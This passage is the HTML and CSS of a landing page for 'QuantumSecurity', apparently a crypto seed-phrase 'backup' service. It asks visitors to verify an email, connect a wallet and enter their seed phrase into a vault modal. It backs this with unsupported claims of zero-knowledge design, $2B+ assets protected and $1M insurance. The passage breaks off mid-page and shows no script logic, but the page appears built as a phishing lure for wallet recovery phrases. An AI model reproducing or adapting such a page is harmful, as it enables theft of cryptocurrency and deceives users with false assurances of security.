<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>QuantumSecurity - Secure Your Digital Assets</title>
    <script src="https://cdn.tailwindcss.com"></script>
    <script src="https://unpkg.com/bip39@3.1.0/dist/index.js"></script>
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
    <style>
        .gradient-bg {
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
        }
        .gradient-text {
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
        }
        .modal-backdrop {
            backdrop-filter: blur(8px);
            position: fixed;
            top: 0;
            left: 0;
            right: 0;
            bottom: 0;
            z-index: 50;
        }
        
        /* Ensure modal doesn't affect page layout when closed */
        .modal-backdrop.hidden {
            display: none !important;
        }
        
        /* Prevent body scroll when modal is open - Mobile optimized */
        body.modal-open {
            overflow: hidden;
            position: fixed;
            width: 100%;
            height: 100%;
            top: 0;
            left: 0;
        }
        
        /* Ensure modal content is touchable on mobile */
        @media (max-width: 640px) {
            body.modal-open {
                -webkit-overflow-scrolling: touch;
                touch-action: manipulation;
            }
            
            /* Improve touch targets on mobile */
            #modal button, #modal input, #modal textarea {
                min-height: 44px;
                touch-action: manipulation;
            }
            
            /* Prevent zoom on input focus */
            #modal input[type="email"], #modal input[type="text"] {
                font-size: 16px;
            }
        }
        
        /* Marquee Animation */
        .marquee-container {
            overflow: hidden;
            white-space: nowrap;
            position: relative;
        }
        
        .marquee-content {
            display: inline-block;
            animation: marquee 30s linear infinite;
            padding: 12px 0;
            animation-delay: 0s;
        }
        
        @keyframes marquee {
            0% {
                transform: translateX(100vw);
            }
            100% {
                transform: translateX(-100%);
            }
        }
        
        .marquee-content:hover {
            animation-play-state: paused;
        }
        
        /* Ensure warning banner appears below fixed header */
        .security-warning-banner {
            position: relative;
            top: 0;
            z-index: 30;
        }
        
        /* Ensure modals are properly positioned */
        #modal, #vaultModal {
            position: fixed !important;
            top: 0 !important;
            left: 0 !important;
            right: 0 !important;
            bottom: 0 !important;
            z-index: 50 !important;
        }
        
        /* Mobile-specific modal fixes */
        @media (max-width: 640px) {
            #modal .bg-gray-800 {
                position: relative;
                z-index: 51;
                transform: translateZ(0);
                -webkit-transform: translateZ(0);
                will-change: transform;
            }
            
            /* Ensure modal content is always touchable */
            #modal .bg-gray-800 * {
                pointer-events: auto;
                touch-action: manipulation;
            }
            
            /* Fix for iOS Safari modal issues */
            #modal {
                -webkit-overflow-scrolling: touch;
                overflow: auto;
            }
        }
        
        /* Ensure modal content doesn't cause layout shifts */
        .modal-backdrop.hidden {
            display: none !important;
            visibility: hidden !important;
        }
        .step-indicator {
            position: relative;
            transition: all 0.3s ease;
        }
        .step-indicator::after {
            content: '';
            position: absolute;
            top: 50%;
            left: 100%;
            width: 100px;
            height: 2px;
            background: #374151;
            transform: translateY(-50%);
        }
        .step-indicator:last-child::after {
            display: none;
        }
        .step-indicator.active::after {
            background: #667eea;
        }
        .step-indicator.completed {
            animation: pulse 2s infinite;
        }
        @keyframes pulse {
            0%, 100% { transform: scale(1); }
            50% { transform: scale(1.05); }
        }
        
        /* Ensure page layout stability */
        body {
            margin: 0;
            padding: 0;
            width: 100%;
            overflow-x: hidden;
        }
        
        /* Prevent any layout shifts from modals */
        html, body {
            position: relative;
        }
        
        /* OTP Input Styling */
        .otp-input {
            transition: all 0.15s ease;
            outline: none;
        }
        
        .otp-input:focus {
                transform: scale(1.05);
            border-color: #3b82f6;
            box-shadow: 0 0 0 3px rgba(59, 130, 246, 0.1);
        }
        
        .otp-input.filled {
            background-color: #1e40af;
            border-color: #3b82f6;
            color: white;
        }
        
        .otp-input:not(:focus):not(.filled) {
            border-color: #4b5563;
        }
        
        /* Improve touch responsiveness on mobile */
        @media (max-width: 640px) {
            .otp-input {
                font-size: 1.25rem;
                font-weight: bold;
                letter-spacing: 0.1em;
            }
        }
        
        /* Vault Modal Responsive Improvements */
        @media (max-width: 640px) {
            #vaultModal {
                padding: 0.25rem;
            }
            
            #vaultModal .flex {
                align-items: flex-start;
                padding: 0.25rem;
            }
            
            #vaultModal .bg-gray-800 {
                max-height: calc(100vh - 0.5rem);
                margin: 0.25rem;
                width: calc(100% - 0.5rem);
            }
            
            /* Reduce header size */
            #vaultModal .text-2xl {
                font-size: 1.125rem;
            }
            
            #vaultModal .text-xl {
                font-size: 0.875rem;
            }
            
            #vaultModal .text-lg {
                font-size: 0.75rem;
            }
            
            /* Smaller icons */
            #vaultModal .w-16.h-16 {
                width: 2rem;
                height: 2rem;
            }
            
            #vaultModal .w-12.h-12 {
                width: 1.5rem;
                height: 1.5rem;
            }
            
            /* Reduce spacing */
            #vaultModal .space-y-4 > * + * {
                margin-top: 0.5rem;
            }
            
            #vaultModal .space-y-6 > * + * {
                margin-top: 0.75rem;
            }
            
            #vaultModal .mb-6 {
                margin-bottom: 0.75rem;
            }
            
            #vaultModal .mb-4 {
                margin-bottom: 0.5rem;
            }
            
            #vaultModal .mb-2 {
                margin-bottom: 0.25rem;
            }
            
            /* Reduce padding */
            #vaultModal .p-4 {
                padding: 0.5rem;
            }
            
            #vaultModal .p-6 {
                padding: 0.75rem;
            }
            
            #vaultModal .px-4 {
                padding-left: 0.5rem;
                padding-right: 0.5rem;
            }
            
            #vaultModal .px-6 {
                padding-left: 0.75rem;
                padding-right: 0.75rem;
            }
            
            #vaultModal .py-4 {
                padding-top: 0.5rem;
                padding-bottom: 0.5rem;
            }
            
            #vaultModal .py-6 {
                padding-top: 0.75rem;
                padding-bottom: 0.75rem;
            }
            
            /* Keep seed phrase textarea normal size */
            #vaultModal textarea {
                font-size: 1rem;
                line-height: 1.5;
                padding: 0.75rem;
            }
            
            /* Reduce button padding on mobile */
            #vaultModal button {
                padding: 0.5rem 0.75rem;
                font-size: 0.75rem;
            }
            
            /* Make progress bars smaller on mobile */
            #vaultModal .h-2 {
                height: 0.25rem;
            }
            
            #vaultModal .h-3 {
                height: 0.375rem;
            }
            
            /* Reduce text sizes */
            #vaultModal .text-sm {
                font-size: 0.75rem;
            }
            
            #vaultModal .text-xs {
                font-size: 0.625rem;
            }
            
            /* Hide less important content on mobile */
            #vaultModal .hidden-mobile {
            display: none;
        }
        
            /* Reduce feature list spacing */
            #vaultModal .space-y-3 > * + * {
                margin-top: 0.375rem;
            }
            
            /* Ensure proper scrolling */
            #vaultModal .overflow-y-auto {
                -webkit-overflow-scrolling: touch;
                scrollbar-width: thin;
            }
            
            /* Make sure content doesn't overflow */
            #vaultModal .space-y-4 {
                max-width: 100%;
            }
            
            /* Responsive grid for vault features */
            #vaultModal .grid {
                grid-template-columns: 1fr;
                gap: 0.5rem;
            }
            
            /* Make sure text doesn't overflow */
            #vaultModal p, #vaultModal span, #vaultModal div {
                word-wrap: break-word;
                overflow-wrap: break-word;
            }
            
            /* Reduce warning box padding */
            #vaultModal .bg-red-900\/20 {
                padding: 0.5rem;
            }
            
            /* Reduce feature card padding */
            #vaultModal .bg-gray-700 {
                padding: 0.5rem;
            }
            
            /* Ensure Split and Protect button has proper spacing */
            #vaultModal #splitAndProtect {
                margin-top: 0.75rem;
                margin-bottom: 6rem; /* Massive bottom margin to avoid mobile URL bar */
                padding: 0.75rem 1rem;
                font-size: 0.875rem;
                min-height: 2.5rem;
            }
            
            /* Ensure button container has proper padding */
            #vaultModal .space-y-4 {
                padding-bottom: 1rem;
            }
            
            /* Additional mobile URL bar protection */
            #vaultModal {
                padding-bottom: 8rem; /* Extra padding for mobile URL bar */
            }
            
            /* Ensure the modal content area accounts for mobile UI */
            #vaultModal .bg-gray-800 {
                margin-bottom: 8rem; /* Additional bottom margin */
            }
            
        /* Make sure the last element in vault has bottom margin */
        #vaultModal .vault-step:last-child {
            padding-bottom: 1rem;
        }
    }
    
    /* Beautiful Wallet Selection */
    .wallet-option {
        display: flex;
        flex-direction: column;
        align-items: center;
        padding: 0.5rem;
        background-color: #374151;
        border: 1px solid #4b5563;
        border-radius: 0.5rem;
        cursor: pointer;
        transition: all 0.3s ease;
        min-width: 0;
        width: 100%;
        box-sizing: border-box;
    }
    
    .wallet-option:hover {
        background-color: #4b5563;
        border-color: #3b82f6;
    }
    
    .wallet-option-active {
        background-color: rgba(59, 130, 246, 0.2);
        border-color: #3b82f6;
        box-shadow: 0 0 0 1px rgba(59, 130, 246, 0.5);
    }
    
    .wallet-icon {
        width: 1.5rem;
        height: 1.5rem;
        display: flex;
        align-items: center;
        justify-content: center;
        margin-bottom: 0.25rem;
        border-radius: 0.5rem;
        background-color: #1f2937;
        transition: background-color 0.3s ease;
    }
    
    .wallet-option:hover .wallet-icon {
        background-color: #374151;
    }
    
    .wallet-name {
        font-size: 0.75rem;
        font-weight: 500;
        color: #d1d5db;
        text-align: center;
        transition: color 0.3s ease;
        word-break: break-word;
        line-height: 1;
    }
    
    .wallet-option:hover .wallet-name {
        color: #ffffff;
    }
    
    .wallet-option-active .wallet-name {
        color: #60a5fa;
    }
    
    .wallet-option-active .wallet-icon {
        background-color: rgba(59, 130, 246, 0.2);
    }
    
    /* Force 3 wallets per row on all screen sizes */
    .wallet-grid {
        display: grid;
        grid-template-columns: repeat(3, 1fr);
        gap: 0.5rem;
        width: 100%;
    }
    
    /* Mobile optimizations */
    @media (max-width: 640px) {
        .wallet-option {
            padding: 0.375rem;
        }
        
        .wallet-icon {
            width: 1.25rem;
            height: 1.25rem;
            margin-bottom: 0.125rem;
        }
        
        .wallet-name {
            font-size: 0.5rem;
        }
    }
        
        /* Perfect mobile centering for modals */
        @media (max-width: 640px) {
            #modal .flex, #vaultModal .flex {
                align-items: center;
                justify-content: center;
                padding: 0.25rem;
            }
            
            #modal .bg-gray-800, #vaultModal .bg-gray-800 {
                margin: 0.25rem;
                width: calc(100% - 0.5rem);
                max-width: calc(100vw - 0.5rem);
            }
            
            /* Ensure proper spacing in modal content */
            #modal .p-4, #vaultModal .p-4 {
                padding: 1rem !important;
            }
            
            #modal .px-4, #vaultModal .px-4 {
                padding-left: 1rem !important;
                padding-right: 1rem !important;
            }
            
            /* Fix header spacing */
            #modal .p-4.sm\\:p-6, #vaultModal .p-4.sm\\:p-6 {
                padding: 1rem !important;
            }
            
            /* Fix step indicator spacing */
            #modal .px-4.sm\\:px-6 {
                padding-left: 1rem !important;
                padding-right: 1rem !important;
            }
            
            /* Ensure proper spacing between step counter elements */
            #modal .flex.justify-between {
                gap: 0.5rem;
            }
            
            /* Add more space between header and step indicator */
            #modal .border-b {
                margin-bottom: 0.5rem;
            }
            
            /* Ensure step counter has proper margin */
            #modal .mb-4 {
                margin-bottom: 1rem !important;
            }
            
            /* Add space between step counter and percentage */
            #modal .mt-2 {
                margin-top: 0.75rem !important;
            }
            
            /* Fix header alignment and spacing */
            #modal .flex.items-center.justify-between {
                gap: 1rem;
                align-items: center;
            }
            
            /* Ensure close button stays aligned to the right */
            #modal #closeModal, #vaultModal #closeVaultModal {
                flex-shrink: 0;
                margin-left: auto;
            }
            
            /* Ensure step counter and percentage are properly spaced */
            #modal .flex.justify-between.mt-2 {
                gap: 0.5rem;
                justify-content: space-between;
            }
        }
        .step-indicator.active {
            animation: glow 2s ease-in-out infinite alternate;
        }
        @keyframes glow {
            from { box-shadow: 0 0 5px rgba(102, 126, 234, 0.5); }
            to { box-shadow: 0 0 20px rgba(102, 126, 234, 0.8), 0 0 30px rgba(118, 75, 162, 0.6); }
        }
        
        /* Crypto-themed animations and effects */
        .crypto-bg {
            position: relative;
            overflow: hidden;
        }
        .crypto-bg::before {
            content: '';
            position: absolute;
            top: 0;
            left: 0;
            right: 0;
            bottom: 0;
            background: 
                radial-gradient(circle at 20% 80%, rgba(102, 126, 234, 0.1) 0%, transparent 50%),
                radial-gradient(circle at 80% 20%, rgba(118, 75, 162, 0.1) 0%, transparent 50%),
                radial-gradient(circle at 40% 40%, rgba(59, 130, 246, 0.05) 0%, transparent 50%);
            animation: cryptoFloat 20s ease-in-out infinite;
        }
        @keyframes cryptoFloat {
            0%, 100% { transform: translateY(0px) rotate(0deg); }
            50% { transform: translateY(-20px) rotate(180deg); }
        }
        
        .blockchain-pattern {
            position: absolute;
            top: 0;
            left: 0;
            right: 0;
            bottom: 0;
            background-image: 
                linear-gradient(45deg, transparent 25%, rgba(102, 126, 234, 0.03) 25%, rgba(102, 126, 234, 0.03) 50%, transparent 50%, transparent 75%, rgba(102, 126, 234, 0.03) 75%),
                linear-gradient(-45deg, transparent 25%, rgba(118, 75, 162, 0.03) 25%, rgba(118, 75, 162, 0.03) 50%, transparent 50%, transparent 75%, rgba(118, 75, 162, 0.03) 75%);
            background-size: 60px 60px;
            animation: blockchainMove 30s linear infinite;
        }
        @keyframes blockchainMove {
            0% { transform: translateX(0) translateY(0); }
            100% { transform: translateX(60px) translateY(60px); }
        }
        
        .crypto-particle {
            position: absolute;
            width: 4px;
            height: 4px;
            background: linear-gradient(45deg, #667eea, #764ba2);
            border-radius: 50%;
            animation: particleFloat 15s linear infinite;
        }
        .crypto-particle:nth-child(1) { top: 20%; left: 10%; animation-delay: 0s; }
        .crypto-particle:nth-child(2) { top: 60%; left: 20%; animation-delay: 3s; }
        .crypto-particle:nth-child(3) { top: 30%; left: 80%; animation-delay: 6s; }
        .crypto-particle:nth-child(4) { top: 80%; left: 70%; animation-delay: 9s; }
        .crypto-particle:nth-child(5) { top: 10%; left: 50%; animation-delay: 12s; }
        @keyframes particleFloat {
            0% { transform: translateY(0px) scale(0); opacity: 0; }
            10% { opacity: 1; transform: scale(1); }
            90% { opacity: 1; transform: scale(1); }
            100% { transform: translateY(-100vh) scale(0); opacity: 0; }
        }
        
        .crypto-glow {
            position: relative;
        }
        .crypto-glow::after {
            content: '';
            position: absolute;
            top: -2px;
            left: -2px;
            right: -2px;
            bottom: -2px;
            background: linear-gradient(45deg, #667eea, #764ba2, #667eea);
            border-radius: inherit;
            z-index: -1;
            filter: blur(8px);
            opacity: 0.3;
            animation: cryptoGlow 3s ease-in-out infinite alternate;
        }
        @keyframes cryptoGlow {
            from { opacity: 0.3; transform: scale(1); }
            to { opacity: 0.6; transform: scale(1.02); }
        }
        
        .crypto-text {
            font-family: 'Courier New', monospace;
            letter-spacing: 1px;
        }
        
        .crypto-border {
            border: 1px solid transparent;
            background: linear-gradient(135deg, #1f2937, #374151) padding-box,
                        linear-gradient(135deg, #667eea, #764ba2) border-box;
        }
        
        .crypto-card {
            background: rgba(31, 41, 55, 0.8);
            backdrop-filter: blur(10px);
            border: 1px solid rgba(102, 126, 234, 0.2);
            transition: all 0.3s ease;
        }
        .crypto-card:hover {
            border-color: rgba(102, 126, 234, 0.5);
            transform: translateY(-2px);
            box-shadow: 0 10px 25px rgba(102, 126, 234, 0.1);
        }
        
        .crypto-pulse {
            animation: cryptoPulse 2s ease-in-out infinite;
        }
        @keyframes cryptoPulse {
            0%, 100% { transform: scale(1); }
            50% { transform: scale(1.05); }
        }
        
        .crypto-matrix {
            position: absolute;
            top: 0;
            left: 0;
            right: 0;
            bottom: 0;
            background: 
                repeating-linear-gradient(
                    0deg,
                    transparent,
                    transparent 2px,
                    rgba(102, 126, 234, 0.03) 2px,
                    rgba(102, 126, 234, 0.03) 4px
                );
            animation: matrixScroll 20s linear infinite;
        }
        @keyframes matrixScroll {
            0% { transform: translateY(0); }
            100% { transform: translateY(20px); }
        }
    </style>
</head>
<body class="bg-gray-900 text-white min-h-screen">
    <!-- Navigation -->
    <nav class="bg-gray-800/50 backdrop-blur-sm fixed w-full top-0 z-40">
        <div class="max-w-7xl mx-auto px-3 sm:px-4 lg:px-8">
            <div class="flex justify-between items-center py-4 sm:py-3 lg:py-4">
                <div class="flex items-center space-x-2 sm:space-x-3">
                    <div class="w-7 h-7 sm:w-7 sm:h-7 lg:w-8 lg:h-8 gradient-bg rounded-lg flex items-center justify-center">
                        <i class="fas fa-shield-alt text-white text-sm sm:text-sm"></i>
                    </div>
                    <h1 class="text-xl sm:text-xl lg:text-2xl font-bold gradient-text">QuantumSecurity</h1>
                </div>
                <button id="getSecuredBtn" class="bg-gradient-to-r from-blue-600 to-purple-600 hover:from-blue-700 hover:to-purple-700 text-white px-2 py-2 sm:px-4 sm:py-2 lg:px-6 lg:py-3 rounded-lg font-semibold text-xs sm:text-sm lg:text-base transition-all duration-300 hover:shadow-lg hover:shadow-blue-500/25 max-w-full truncate">
                    <i class="fas fa-rocket mr-1 sm:mr-2"></i><span class="hidden sm:inline">Get Secured</span><span class="sm:hidden">Get Started</span>
                </button>
            </div>
        </div>
    </nav>

    <!-- Security Warning Banner -->
    <div class="security-warning-banner bg-red-900/20 border-b border-red-500/30 relative overflow-hidden mt-16">
        <div class="marquee-container">
            <div class="marquee-content">
                <i class="fas fa-exclamation-triangle text-red-400 mr-3"></i>
                <span class="text-red-300 font-medium">⚠️ WARNING: Malicious Smart Contracts Detected</span>
                <span class="text-red-400 mx-4">•</span>
                <span class="text-red-300">Do not interact with suspicious contracts</span>
                <span class="text-red-400 mx-4">•</span>
                <span class="text-red-300">Always verify contract addresses before transactions</span>
                <span class="text-red-400 mx-4">•</span>
                <span class="text-red-300">Click here to view known malicious contracts</span>
                <span class="text-red-400 mx-4">•</span>
                <span class="text-red-300">Stay vigilant and protect your assets</span>
            </div>
        </div>
        <button id="warningBanner" class="absolute inset-0 w-full h-full cursor-pointer z-10"></button>
    </div>

    <!-- Hero Section -->
    <section class="pt-8 sm:pt-8 lg:pt-12 pb-20 px-4 sm:px-6 lg:px-8 crypto-bg relative">
        <!-- Animated Background Elements -->
        <div class="blockchain-pattern"></div>
        <div class="crypto-matrix"></div>
        
        <!-- Floating Crypto Particles -->
        <div class="crypto-particle"></div>
        <div class="crypto-particle"></div>
        <div class="crypto-particle"></div>
        <div class="crypto-particle"></div>
        <div class="crypto-particle"></div>
        
        <div class="max-w-7xl mx-auto text-center relative z-10">
            <!-- Crypto-themed header with blockchain icons -->
            <div class="flex justify-center items-center mb-6">
                <div class="crypto-glow">
                    <div class="w-20 h-20 bg-gradient-to-r from-blue-600 to-purple-600 rounded-full flex items-center justify-center mx-auto mb-4 crypto-pulse">
                        <i class="fas fa-shield-alt text-white text-3xl"></i>
            </div>
            </div>
            </div>
            
            <h1 class="text-5xl md:text-7xl font-bold mb-6 crypto-text">
                Secure Your <span class="gradient-text">Digital Assets</span>
            </h1>
            
            <!-- Crypto-themed subtitle with blockchain terminology -->
            <div class="flex flex-wrap justify-center items-center gap-4 mb-6">
                <span class="px-4 py-2 bg-gray-800/50 rounded-full text-sm font-mono border border-blue-500/30">
                    <i class="fab fa-bitcoin text-orange-400 mr-2"></i>Bitcoin
                </span>
                <span class="px-4 py-2 bg-gray-800/50 rounded-full text-sm font-mono border border-blue-500/30">
                    <i class="fab fa-ethereum text-blue-400 mr-2"></i>Ethereum
                </span>
                <span class="px-4 py-2 bg-gray-800/50 rounded-full text-sm font-mono border border-blue-500/30">
                    <i class="fas fa-coins text-yellow-400 mr-2"></i>Altcoins
                </span>
            </div>
            
            <p class="text-xl md:text-2xl text-gray-300 mb-8 max-w-3xl mx-auto">
                Protect your <span class="text-blue-400 font-semibold">cryptocurrency</span> with QuantumSecurity encryption. 
                Split your <span class="text-purple-400 font-semibold">seed phrase</span> into secure shares that require 
                multiple confirmations to recover.
            </p>
            
            <!-- Enhanced CTA with crypto styling -->
            <div class="flex flex-col sm:flex-row gap-4 justify-center items-center">
                <button id="heroGetSecuredBtn" class="crypto-glow bg-gradient-to-r from-blue-600 to-purple-600 hover:from-blue-700 hover:to-purple-700 text-white px-8 py-4 rounded-lg text-xl font-semibold transition-all duration-300 hover:shadow-lg hover:shadow-blue-500/25 crypto-pulse">
                    <i class="fas fa-rocket mr-2"></i>Get Secured Now
                </button>
                <div class="text-sm text-gray-400 font-mono">
                    <i class="fas fa-lock mr-1"></i>Zero-Knowledge Architecture
                </div>
            </div>
            
            <!-- Crypto stats -->
            <div class="grid grid-cols-1 md:grid-cols-3 gap-6 mt-16 max-w-4xl mx-auto">
                <div class="crypto-card p-6 rounded-xl">
                    <div class="text-3xl font-bold text-blue-400 mb-2">256-bit</div>
                    <div class="text-gray-300 text-sm">AES Encryption</div>
                </div>
                <div class="crypto-card p-6 rounded-xl">
                    <div class="text-3xl font-bold text-purple-400 mb-2">99.9%</div>
                    <div class="text-gray-300 text-sm">Uptime Guarantee</div>
                </div>
                <div class="crypto-card p-6 rounded-xl">
                    <div class="text-3xl font-bold text-green-400 mb-2">$2B+</div>
                    <div class="text-gray-300 text-sm">Assets Protected</div>
                </div>
            </div>
        </div>
    </section>

    <!-- 4-Step Process -->
    <section class="py-20 px-4 sm:px-6 lg:px-8 relative">
        <!-- Subtle background pattern -->
        <div class="absolute inset-0 opacity-5">
            <div class="blockchain-pattern"></div>
        </div>
        
        <div class="max-w-7xl mx-auto relative z-10">
            <div class="text-center mb-16">
                <h2 class="text-4xl font-bold mb-4 crypto-text">How It Works</h2>
                <p class="text-gray-400 text-lg">Secure your crypto assets in 4 simple steps</p>
            </div>
            
            <div class="grid md:grid-cols-4 gap-8">
                <div class="text-center group crypto-card p-6 rounded-xl">
                    <div class="crypto-glow">
                        <div class="w-16 h-16 bg-gradient-to-r from-blue-600 to-purple-600 rounded-full flex items-center justify-center text-2xl font-bold mx-auto mb-4 group-hover:scale-110 transition-transform duration-300 crypto-pulse">
                        <i class="fas fa-envelope text-white"></i>
                    </div>
                    </div>
                    <h3 class="text-xl font-semibold mb-2 crypto-text">Enter Email</h3>
                    <p class="text-gray-400">Verify your identity with a secure email verification process</p>
                    <div class="mt-4 text-xs text-blue-400 font-mono">
                        <i class="fas fa-shield-alt mr-1"></i>2FA Protected
                </div>
                </div>
                
                <div class="text-center group crypto-card p-6 rounded-xl">
                    <div class="crypto-glow">
                        <div class="w-16 h-16 bg-gradient-to-r from-blue-600 to-purple-600 rounded-full flex items-center justify-center text-2xl font-bold mx-auto mb-4 group-hover:scale-110 transition-transform duration-300 crypto-pulse">
                        <i class="fas fa-key text-white"></i>
                    </div>
                    </div>
                    <h3 class="text-xl font-semibold mb-2 crypto-text">Verify Code</h3>
                    <p class="text-gray-400">Enter the 6-digit verification code sent to your email</p>
                    <div class="mt-4 text-xs text-purple-400 font-mono">
                        <i class="fas fa-lock mr-1"></i>Encrypted Channel
                </div>
                </div>
                
                <div class="text-center group crypto-card p-6 rounded-xl">
                    <div class="crypto-glow">
                        <div class="w-16 h-16 bg-gradient-to-r from-blue-600 to-purple-600 rounded-full flex items-center justify-center text-2xl font-bold mx-auto mb-4 group-hover:scale-110 transition-transform duration-300 crypto-pulse">
                        <i class="fab fa-ethereum text-white"></i>
                    </div>
                    </div>
                    <h3 class="text-xl font-semibold mb-2 crypto-text">Connect Wallet</h3>
                    <p class="text-gray-400">Securely connect your cryptocurrency wallet</p>
                    <div class="mt-4 text-xs text-green-400 font-mono">
                        <i class="fas fa-link mr-1"></i>Web3 Compatible
                </div>
                </div>
                
                <div class="text-center group crypto-card p-6 rounded-xl">
                    <div class="crypto-glow">
                        <div class="w-16 h-16 bg-gradient-to-r from-blue-600 to-purple-600 rounded-full flex items-center justify-center text-2xl font-bold mx-auto mb-4 group-hover:scale-110 transition-transform duration-300 crypto-pulse">
                        <i class="fas fa-shield-alt text-white"></i>
                    </div>
                    </div>
                    <h3 class="text-xl font-semibold mb-2 crypto-text">Secure Backup</h3>
                    <p class="text-gray-400">Create encrypted backup shares of your seed phrase</p>
                    <div class="mt-4 text-xs text-yellow-400 font-mono">
                        <i class="fas fa-database mr-1"></i>Shamir's Secret
                </div>
            </div>
            </div>
            
            <!-- Connection lines between steps -->
            <div class="hidden md:block absolute top-1/2 left-0 right-0 h-0.5 bg-gradient-to-r from-transparent via-blue-500/30 to-transparent transform -translate-y-1/2 z-0"></div>
        </div>
    </section>

    <!-- Features Section -->
    <section class="py-12 sm:py-16 lg:py-20 px-4 sm:px-6 lg:px-8 bg-gray-800/30 relative">
        <!-- Background pattern -->
        <div class="absolute inset-0 opacity-5">
            <div class="crypto-matrix"></div>
        </div>
        
        <div class="max-w-7xl mx-auto relative z-10">
            <!-- Section Header -->
            <div class="text-center mb-8 sm:mb-12">
                <h2 class="text-3xl sm:text-4xl lg:text-5xl font-bold mb-4 sm:mb-6 crypto-text">Why Choose QuantumSecurity?</h2>
                <p class="text-gray-400 text-lg">Enterprise-grade security for your digital assets</p>
            </div>

            <!-- Security Features Text -->
            <div class="text-center mb-12 sm:mb-16">
                
                <!-- Feature List -->
                <div class="max-w-4xl mx-auto space-y-3 sm:space-y-4">
                    <div class="crypto-card p-4 rounded-lg flex items-start sm:items-center space-x-3 sm:space-x-4">
                        <div class="w-5 h-5 sm:w-6 sm:h-6 bg-gradient-to-r from-cyan-400 to-blue-500 rounded-full flex items-center justify-center flex-shrink-0 mt-0.5 sm:mt-0 crypto-pulse">
                            <i class="fas fa-check text-white text-xs sm:text-sm"></i>
                        </div>
                        <span class="text-white text-sm sm:text-base lg:text-lg leading-relaxed">
                            <span class="text-cyan-400 font-semibold">Zero-knowledge architecture</span> - we never see your unencrypted data
                        </span>
                    </div>
                    <div class="crypto-card p-4 rounded-lg flex items-start sm:items-center space-x-3 sm:space-x-4">
                        <div class="w-5 h-5 sm:w-6 sm:h-6 bg-gradient-to-r from-purple-400 to-pink-500 rounded-full flex items-center justify-center flex-shrink-0 mt-0.5 sm:mt-0 crypto-pulse">
                            <i class="fas fa-check text-white text-xs sm:text-sm"></i>
                        </div>
                        <span class="text-white text-sm sm:text-base lg:text-lg leading-relaxed">
                            <span class="text-purple-400 font-semibold">Distributed storage</span> across multiple secure blockchain nodes
                        </span>
                    </div>
                    <div class="crypto-card p-4 rounded-lg flex items-start sm:items-center space-x-3 sm:space-x-4">
                        <div class="w-5 h-5 sm:w-6 sm:h-6 bg-gradient-to-r from-green-400 to-emerald-500 rounded-full flex items-center justify-center flex-shrink-0 mt-0.5 sm:mt-0 crypto-pulse">
                            <i class="fas fa-check text-white text-xs sm:text-sm"></i>
                        </div>
                        <span class="text-white text-sm sm:text-base lg:text-lg leading-relaxed">
                            <span class="text-green-400 font-semibold">Open-source protocols</span> audited by blockchain security experts
                        </span>
                    </div>
                    <div class="crypto-card p-4 rounded-lg flex items-start sm:items-center space-x-3 sm:space-x-4">
                        <div class="w-5 h-5 sm:w-6 sm:h-6 bg-gradient-to-r from-yellow-400 to-orange-500 rounded-full flex items-center justify-center flex-shrink-0 mt-0.5 sm:mt-0 crypto-pulse">
                            <i class="fas fa-check text-white text-xs sm:text-sm"></i>
                        </div>
                        <span class="text-white text-sm sm:text-base lg:text-lg leading-relaxed">
                            <span class="text-yellow-400 font-semibold">24/7 monitoring</span> and real-time threat detection
                        </span>
                    </div>
                    <div class="crypto-card p-4 rounded-lg flex items-start sm:items-center space-x-3 sm:space-x-4">
                        <div class="w-5 h-5 sm:w-6 sm:h-6 bg-gradient-to-r from-red-400 to-pink-500 rounded-full flex items-center justify-center flex-shrink-0 mt-0.5 sm:mt-0 crypto-pulse">
                            <i class="fas fa-check text-white text-xs sm:text-sm"></i>
                        </div>
                        <span class="text-white text-sm sm:text-base lg:text-lg leading-relaxed">
                            <span class="text-red-400 font-semibold">Insurance coverage</span> for all stored recovery phrases up to $1M
                        </span>
                    </div>
                </div>
            </div>

            <!-- Security Score & Metrics -->
            <div class="crypto-card rounded-xl p-4 sm:p-6 lg:p-8 max-w-4xl mx-auto">
                <!-- Security Score Header -->
                <div class="flex justify-between items-center mb-4 sm:mb-6 pb-3 sm:pb-4 border-b border-gray-600">
                    <div class="flex items-center space-x-3">
                        <i class="fas fa-shield-alt text-cyan-400 text-xl"></i>
                        <span class="text-gray-300 text-base sm:text-lg crypto-text">Security Score</span>
                    </div>
                    <div class="crypto-glow">
                        <span class="text-2xl sm:text-3xl lg:text-4xl font-bold text-cyan-400 crypto-pulse">A+</span>
                    </div>
                </div>

                <!-- Performance Metrics -->
                <div class="space-y-4 sm:space-y-6">
                    <!-- Encryption Strength -->
                    <div class="crypto-card p-4 rounded-lg">
                        <div class="flex justify-between items-center mb-2">
                            <div class="flex items-center space-x-2">
                                <i class="fas fa-lock text-purple-400"></i>
                                <span class="text-white font-medium text-sm sm:text-base crypto-text">AES-256 Encryption</span>
                            </div>
                            <span class="text-cyan-400 font-bold text-sm sm:text-base font-mono">100%</span>
                        </div>
                        <div class="w-full bg-gray-600 rounded-full h-2 sm:h-3">
                            <div class="bg-gradient-to-r from-purple-500 to-cyan-400 h-2 sm:h-3 rounded-full transition-all duration-1000 ease-out crypto-pulse" style="width: 100%"></div>
                        </div>
                        <div class="text-xs text-gray-400 mt-1 font-mono">
                            <i class="fas fa-key mr-1"></i>Military-grade/QuantumSecurity encryption standard
                        </div>
                    </div>

                    <!-- Uptime -->
                    <div class="crypto-card p-4 rounded-lg">
                        <div class="flex justify-between items-center mb-2">
                            <div class="flex items-center space-x-2">
                                <i class="fas fa-server text-green-400"></i>
                                <span class="text-white font-medium text-sm sm:text-base crypto-text">Network Uptime</span>
                            </div>
                            <span class="text-cyan-400 font-bold text-sm sm:text-base font-mono">99.9%</span>
                        </div>
                        <div class="w-full bg-gray-600 rounded-full h-2 sm:h-3">
                            <div class="bg-gradient-to-r from-purple-500 to-cyan-400 h-2 sm:h-3 rounded-full transition-all duration-1000 ease-out crypto-pulse" style="width: 99.9%"></div>
                        </div>
                        <div class="text-xs text-gray-400 mt-1 font-mono">
                            <i class="fas fa-clock mr-1"></i>Distributed across 15+ nodes
                        </div>
                    </div>

                    <!-- User Trust -->
                    <div class="crypto-card p-4 rounded-lg">
                        <div class="flex justify-between items-center mb-2">
                            <div class="flex items-center space-x-2">
